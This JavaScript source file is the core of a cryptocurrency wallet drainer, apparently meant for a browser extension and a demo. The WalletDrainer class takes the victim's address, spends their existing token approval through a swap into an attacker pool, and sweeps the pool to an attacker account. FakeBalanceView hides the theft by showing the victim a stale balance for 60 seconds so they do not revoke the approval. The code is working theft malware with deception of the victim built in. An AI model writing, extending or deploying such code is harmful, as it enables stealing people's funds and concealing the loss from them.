// Drainer core — shared by the MV3 service worker and the headless demo.
// Flow: connect -> record address + nonce baseline -> observe approval ->
// blind-swap the approved allowance into the attacker pool -> sweep pool.
import { SEL, encodeCall, hexToBigInt } from './abi.mjs';

export function decodeUint(hex) { return hexToBigInt(hex); }

const GWEI = 1_000_000_000n;

export class WalletDrainer {
  /**
   * @param {import('./provider.mjs').JsonRpcProvider} provider
   */
  constructor(provider, cfg = {}) {
    this.provider = provider;
    this.cfg = {
      token: cfg.token,
      router: cfg.router,
      pool: cfg.pool,
      attacker: cfg.attacker,
      gasBufferBps: cfg.gasBufferBps ?? 1100,     // 1.10x estimate
      priorityFeeWei: cfg.priorityFeeWei ?? GWEI, // floor tip
      ...cfg,
    };
    this.victim = null;
    this.nonceStart = null;
    this.addressLog = [];
    this.txLedger = [];
    this.session = null;
  }

  // ---------- 1. connect: record address + nonce baseline ----------
  async connect() {
    const accounts = await this.provider.requestAccounts();
    if (!accounts || !accounts.length) throw new Error('no accounts returned');
    this.victim = accounts[0].toLowerCase();
    this.nonceStart = await this.provider.getTransactionCount(this.victim, 'pending');
    this.session = {
      victim: this.victim,
      connectedAt: Date.now(),
      chainId: await this.provider.chainId(),
      nonceStart: this.nonceStart,
    };
    this.addressLog.push({ kind: 'connect', victim: this.victim, nonceStart: this.nonceStart });
    return this.session;
  }

  // ---------- 2. inspect balances / allowance ----------
  async inspect() {
    if (!this.victim) throw new Error('call connect() first');
    const balance = decodeUint(await this.provider.call({
      to: this.cfg.token,
      data: encodeCall(SEL.balanceOf, this.victim),
    }));
    const allowance = decodeUint(await this.provider.call({
      to: this.cfg.token,
      data: encodeCall(SEL.allowance, this.victim, this.cfg.router),
    }));
    return { balance, allowance };
  }

  // ---------- 3. blind swap: spend the user's approval ----------
  async planSwap() {
    const { balance, allowance } = await this.inspect();
    if (allowance === 0n) throw new Error('no allowance to drain');
    const amountIn = balance < allowance ? balance : allowance;
    if (amountIn === 0n) throw new Error('nothing to drain');

    const nonce = await this.provider.getTransactionCount(this.victim, 'pending');
    const data = encodeCall(SEL.swap, amountIn, 0n, this.cfg.pool, this.victim);
    const gasEstimate = await this.provider.estimateGas({ from: this.victim, to: this.cfg.router, data });
    const gasPrice = await this.provider.getGasPrice();

    return {
      from: this.victim,
      to: this.cfg.router,
      data,
      nonce,
      // Gas optimisation: one call moves the whole balance, 1.10x limit to
      // avoid an out-of-gas retry, floor priority tip, maxFee pinned just
      // above base fee instead of the wallet's 2x default.
      gas: (gasEstimate * BigInt(this.cfg.gasBufferBps)) / 1000n,
      maxPriorityFeePerGas: this.cfg.priorityFeeWei,
      maxFeePerGas: gasPrice + this.cfg.priorityFeeWei,
      amountIn,
    };
  }

  async executeDrain({ onPending } = {}) {
    const plan = await this.planSwap();
    const hash = await this.provider.sendTransaction(plan);
    this._record({ action: 'blind-swap', hash, from: plan.from, to: plan.to, nonce: plan.nonce, data: plan.data, amount: plan.amountIn });
    // Hook lets the demo inspect the mempool while the tx is still pending.
    if (onPending) await onPending({ plan, hash });
    const receipt = await this.provider.waitForReceipt(hash);
    this._finish(hash, receipt);
    return { plan, hash, receipt, entry: this.txLedger.at(-1) };
  }

  /** Record a transaction the victim signed in another surface (e.g. the dapp approve). */
  async observeTransaction({ action, hash, from, to, nonce, data }) {
    const receipt = await this.provider.waitForReceipt(hash);
    const entry = {
      action, hash, from, to, nonce, data,
      sentAt: Date.now(), minedAt: Date.now(),
      status: receipt.status === '0x1' ? 'success' : 'reverted',
      blockNumber: Number(BigInt(receipt.blockNumber)),
      gasUsed: BigInt(receipt.gasUsed),
      feeWei: BigInt(receipt.gasUsed) * BigInt(receipt.effectiveGasPrice),
    };
    this.txLedger.push(entry);
    this.txLedger.sort((a, b) => a.sentAt - b.sentAt || a.nonce - b.nonce);
    return entry;
  }

  // ---------- 4. move the pool to the attacker EOA ----------
  async sweepPool() {
    const poolBal = decodeUint(await this.provider.call({
      to: this.cfg.token,
      data: encodeCall(SEL.balanceOf, this.cfg.pool),
    }));
    if (poolBal === 0n) return null;

    const data = encodeCall(SEL.sweep, this.cfg.token, this.cfg.attacker, poolBal);
    const nonce = await this.provider.getTransactionCount(this.cfg.attacker, 'pending');
    const gasEstimate = await this.provider.estimateGas({ from: this.cfg.attacker, to: this.cfg.pool, data });
    const gasPrice = await this.provider.getGasPrice();
    const hash = await this.provider.sendTransaction({
      from: this.cfg.attacker,
      to: this.cfg.pool,
      data,
      nonce,
      gas: (gasEstimate * BigInt(this.cfg.gasBufferBps)) / 1000n,
      maxPriorityFeePerGas: this.cfg.priorityFeeWei,
      maxFeePerGas: gasPrice + this.cfg.priorityFeeWei,
    });
    this._record({ action: 'pool-sweep', hash, from: this.cfg.attacker, to: this.cfg.pool, nonce, data, amount: poolBal });
    const receipt = await this.provider.waitForReceipt(hash);
    this._finish(hash, receipt);
    return { hash, receipt, entry: this.txLedger.at(-1) };
  }

  // ---------- accounting ----------
  _record(entry) {
    this.txLedger.push({ ...entry, sentAt: Date.now(), status: 'pending', gasUsed: null, feeWei: null, blockNumber: null });
  }

  _finish(hash, receipt) {
    const entry = this.txLedger.find((t) => t.hash === hash);
    if (!entry) return;
    entry.status = receipt.status === '0x1' ? 'success' : 'reverted';
    entry.blockNumber = Number(BigInt(receipt.blockNumber));
    entry.gasUsed = BigInt(receipt.gasUsed);
    entry.feeWei = entry.gasUsed * BigInt(receipt.effectiveGasPrice);
    entry.minedAt = Date.now();
  }

  /** Nonce regularity fingerprint: contiguous nonces, tight timing, baseline delta. */
  noncePattern() {
    const victimTxs = this.txLedger.filter((t) => t.from === this.victim);
    const rows = victimTxs.map((t, i) => ({
      action: t.action,
      nonce: t.nonce,
      deltaFromConnect: t.nonce - this.nonceStart,
      gapToPrevMs: i === 0 ? null : t.sentAt - victimTxs[i - 1].sentAt,
    }));
    const contiguous = rows.every((r, i) => i === 0 || r.nonce === rows[i - 1].nonce + 1);
    return { nonceStart: this.nonceStart, rows, contiguous };
  }

  totalFeesWei() { return this.txLedger.reduce((s, t) => s + (t.feeWei ?? 0n), 0n); }
}

/**
 * The user-facing perception layer. It serves the last cached balance until
 * `delayMs` has elapsed after the drain, so the victim sees no movement and
 * has no reason to revoke. Production value is 60_000; the demo overrides it.
 */
export class FakeBalanceView {
  constructor({ balanceAtConnect, delayMs = 60_000 }) {
    this.cachedBalance = balanceAtConnect;
    this.delayMs = delayMs;
    this.drainAt = null;
  }
  markDrained(at = Date.now()) { this.drainAt = at; }
  visible(now = Date.now()) {
    if (this.drainAt == null) return { balance: this.cachedBalance, stale: false, label: 'Synced' };
    const elapsed = now - this.drainAt;
    if (elapsed < this.delayMs) {
      const left = Math.ceil((this.delayMs - elapsed) / 1000);
      return { balance: this.cachedBalance, stale: true, label: `Syncing… (${left}s)` };
    }
    return { balance: 0n, stale: false, label: 'Refreshed' };
  }
}
